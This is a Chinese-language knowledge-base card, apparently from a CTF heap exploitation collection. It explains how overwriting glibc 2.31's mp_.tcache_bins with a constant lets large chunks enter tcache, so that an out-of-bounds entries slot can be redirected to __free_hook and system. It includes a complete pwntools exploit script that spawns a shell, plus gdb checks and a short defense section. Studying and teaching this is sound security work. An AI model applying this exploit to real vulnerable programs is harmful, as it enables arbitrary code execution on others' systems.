---
id: binary-pwn-heap-mp-tcache-bins-constant-write-oob-entries-freehook
title: 一次任意写常量放大 mp_.tcache_bins：大 chunk 进 tcache 后越界 entries 槽位落在可控相邻 chunk，覆盖为 __free_hook 再写 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: mp-tcache-bins-constant-write-oob-entries-freehook
tags:
- pwn
- heap
- glibc
- tcache
- mp
- free-hook
- arbitrary-write
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1126
  verified_at: '2026-12-13T06:36:31+08:00'
  notes: 已对照原文全文与13张图片核对：程序无UAF(delete清零)、edit一次性任意地址写常量0xA2C2A、add限0x90<size<=0x1000、show泄露unsorted残留，偏移mp_=libc+0x1ec280+0x50/free_hook+0x1eee48/system+0x52290与exp及gdb图一致，entries[79]落点为相邻chunk用户+0x68(2.31结构0x240/chunk0x250)；修正原卡两处技术描述(程序并非只能申请大chunk；tcache_perthread_struct尺寸与counts[79]位置)；与UAF+largebin卡判append_scenario理由成立；无比赛名/来源泄漏；原文未明确受影响版本，未填；未复跑exp
url: /docs/binary/pwn/heap/binary-pwn-heap-mp-tcache-bins-constant-write-oob-entries-freehook/
draft: false
kb_aliases:
- mp_ 结构体攻击
- tcache_bins 放大
- 大 chunk 进 tcache
- tcache 越界 entries 槽位
- 666666 任意写
- 一次任意地址写常量
- __free_hook 覆写
---

## 一句话结论

堆题若提供"一次把某个固定大常量写到任意地址"的原语，且程序以大于 tcache 默认上限的大 chunk（如 0x500）为主要操作对象，可把 libc 的 `mp_.tcache_bins` 改成超大值，使这些大 chunk 释放时也进入 tcache；其越界 `tc_idx` 对应的 `entries[tc_idx]` 槽位落在堆上相邻且程序可控的 chunk 内，重分配该 chunk 直接改写槽位为 `__free_hook`，下一次同尺寸 malloc 即从 `__free_hook` 返回，写入 `system` 后 free 含 `/bin/sh` 的块即可 getshell。

## 原理

- **tcache 准入条件**：free 一个 chunk 时，glibc 计算 `tc_idx = csize2tidx(chunksize)`，只有 `tc_idx < mp_.tcache_bins` 才把它放进 tcache。`mp_` 是 libc 中的 `malloc_par` 结构，`tcache_bins` 默认 64（`mp_+0x50`，glibc 2.31）。
- **大 chunk 的 tc_idx 超界**：0x500 的 chunk 实际尺寸 0x510，`tc_idx = (0x510 - 0x20) / 0x10 = 0x4F = 79 > 64`，默认不会进 tcache（走 unsorted bin）。把 `tcache_bins` 改成 666666（`0xA2C2A`）后，79 < 666666 成立，0x500 的 chunk 释放即进入 tcache。
- **越界 entries 槽位落到相邻堆块**：tcache 的元数据在堆上首个 `tcache_perthread_struct` 堆块里（glibc 2.31：`char counts[64]` + `entries[64]`，共 0x240 字节，chunk 大小 0x250）。索引 79 越过 `entries` 数组末尾：`entries[79]` 落在该堆块之后、紧邻的第一个程序 chunk 用户数据内（本例 +0x68 处）；`counts[79]` 越过 counts 数组、读到 entries 区域内的字节（初始为 0）。计数检查 `counts[79] < tcache_count` 通过后，free 时把释放 chunk 的地址写入 `entries[79]` 槽位。
- **为什么能用"写常量"完成**：与 largebin attack 需要往目标写一个堆指针不同，本手法只要求把 `tcache_bins` 改成一个足够大的值，因此"把固定常量 0xA2C2A 写到 mp_+0x50"就够（本例 edit 功能正是 `read 8 字节地址 → *addr = 0xA2C2A`）。`mp_` 地址由 libc 泄露 + 固定偏移得到。
- **槽位覆盖成 __free_hook**：槽位地址相对堆布局是稳定的。先 free 大 chunk 让 `entries[79]` 写入该槽位；再 free 承载槽位的 chunk 并重新申请回来，把该偏移处写成 `__free_hook`——此时 `entries[79]` 就被改成 `__free_hook`。下一次同尺寸 malloc 把 `entries[79]` 当作 tcache 头返回，即得到一个指向 `__free_hook` 的"chunk"，写入 `system` 后，free 一个内容为 `/bin/sh\x00` 的块即触发 `system("/bin/sh")`。
- **版本与环境**：例题为 glibc 2.31（存在 `__free_hook`，tcache next 无 safe-linking；偏移示例 `mp_ = libc+0x1EC280`、`free_hook = libc+0x1EEE48`、`system = libc+0x52290`，均随 libc 构建变化需重核）。2.32+ 的 safe-linking 会编码已释放 chunk 里的 next；2.34+ 移除 `__free_hook`，尾链需改为 FSOP/栈 ROP。

## 触发条件

- glibc ≤2.33（有 `__free_hook` 可写）；目标 libc 已知或可换算 `mp_`、`__free_hook`、`system` 偏移。
- 程序存在一次（或多次）"向任意地址写固定大常量"的原语，且该常量足够大（大于所用 chunk 的 `tc_idx` 即可，本例 0xA2C2A）。
- 能申请/释放大于 tcache 默认上限（0x410）的大 chunk（本例 0x500），且堆布局中越界 `entries[tc_idx]` 槽位落在攻击者可重新申请并写内容的 chunk 内（通常为紧邻 tcache_perthread_struct 的首个 chunk，可 gdb 确认）。
- 有 libc 地址泄露（本例 free 后重新申请，show 出 unsorted bin 残留的 main_arena 指针）。
- 越界的 `counts[tc_idx]` 字节为 0（或小于 `tcache_count`），使计数检查通过。

## 利用步骤

1. 申请若干 0x500 的大 chunk 并做堆布局（如额外申请 0xa0 块）；free 一个再把同尺寸申请回来，`show` 读出 unsorted bin 残留指针，减去偏移得 libc 基址。
2. gdb 中 `p &mp_`、`p mp_` 确认 `mp_` 地址与 `tcache_bins` 偏移（本例 `0x1EC280+0x50`），并确认初始值为 64。
3. 用任意写原语把 666666（`0xA2C2A`）写入 `mp_+0x50`；`p mp_` 复核 `tcache_bins = 666666`。
4. free 一个 0x500 chunk，gdb 确认该 chunk 地址及 `entries[79]` 槽位的落点（本例落在首个程序 chunk 用户数据 +0x68）。
5. free 承载槽位的 chunk（chunk0）后重新 `add(0x500, filler + p64(__free_hook))`，把槽位改成 `__free_hook`（filler 长度 = 槽位偏移）。
6. 再 `add(0x500, p64(system))`：malloc 返回 `__free_hook` 并写入 `system`；gdb `tel __free_hook` 可见其指向 system。
7. free 内容为 `/bin/sh\x00` 的 chunk，触发 `__free_hook("/bin/sh")` = `system("/bin/sh")`。

## PoC

```python
from pwn import *
context(log_level='debug', os='linux', arch='amd64')

def add(size, content):
    menu(1); p.sendafter("Size :", str(size)); p.sendafter("Content :", content)
def dele(idx):
    menu(2); p.sendlineafter("Index :", str(idx))
def edit(addr):
    menu(3); p.sendafter("content :", p64(addr))   # 程序内 *addr = 0xA2C2A
def show(idx):
    menu(4); p.sendlineafter("Index :", str(idx))

add(0x500, b'a')          # 0
add(0x500, b'/bin/sh\x00')# 1
add(0x500, b'b')          # 2
add(0x500, b'c')          # 3
add(0xa0, b'top')         # 4 堆布局
dele(2)
add(0x500, b'z'*8)        # 5 重新申请读出残留指针
show(5)
libc = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x1ecbe0

system    = libc + 0x52290
free_hook = libc + 0x1eee48
mp        = libc + 0x1ec280 + 0x50       # &mp_.tcache_bins

edit(mp)                  # tcache_bins = 0xA2C2A
dele(3)                   # 0x500 chunk 进 tcache，entries[79] 写入槽位
dele(0)                   # 释放承载槽位的 chunk
add(0x500, b'\x00'*0x68 + p64(free_hook))  # 槽位改写为 __free_hook
add(0x500, p64(system))   # malloc 返回 __free_hook 并写入 system
dele(1)                   # free("/bin/sh") -> system("/bin/sh")
p.interactive()
```

```text
gdb 复核要点：
p &mp_                  -> 0x... <mp_>
p mp_.tcache_bins       -> 64（改前） / 666666（改后）
tel __free_hook         -> 0x... <__free_hook> -> 0x... <system>
```

## 变体与关联

- 同族手法：用 largebin attack 覆写 `mp_.tcache_bins` 再毒化 `__free_hook`，见 [[binary-pwn-heap-uaf-largebin-mp-tcache-bins-freehook-system]]；largebin 改 `tcache_bins` 后走栈 ROP，见 [[binary-pwn-heap-largebin-attack-mp-tcache-bins-stack-rop]]；无泄露场景下把 stdout 指针预置到越界 `entries[tc_idx]` 落点再 FSOP，见 [[binary-pwn-heap-leakless-mp-tcache-bins-stdout-fsop]]。
- 变体：写常量的原语可换成任意"能把 `tcache_bins` 改大"的能力（加法、自增、堆溢出覆盖 libc 全局等），核心是越过 `tc_idx < tcache_bins` 判断。
- 变体：尾链不写 `__free_hook`，也可把越界槽位改成 `environ` 附近地址做栈泄露、或 stdio 结构做 FSOP。
- 边界：glibc 2.32+ safe-linking 会编码 chunk 内 next 指针；2.34+ 无 `__free_hook`。越界槽位偏移依赖堆布局与 libc 版本，换环境必须用 gdb 重新定位。

## 检测与防御

- 检测（分析视角）：堆菜单程序出现"一次任意地址写固定大常量"的功能（如 `*addr = 0x...`）、只允许大尺寸 chunk、show 可读 unsorted bin 残留，是 mp_ 攻击的典型特征；gdb 中 `mp_.tcache_bins` 被改成异常大值应立即怀疑。
- 防御（实现视角）：消除任意写原语；使用 glibc 2.34+（移除 hook、safe-linking）并开启 tcache 检查；对 `mp_` 等分配器全局结构所在页做只读加固（如 mseal/自定义分配器）可提高利用门槛。
- 安全注意：复现需匹配目标 libc 版本与堆布局，不同 libc 构建的 `mp_`/`__free_hook` 偏移差异很大，不可直接套用。
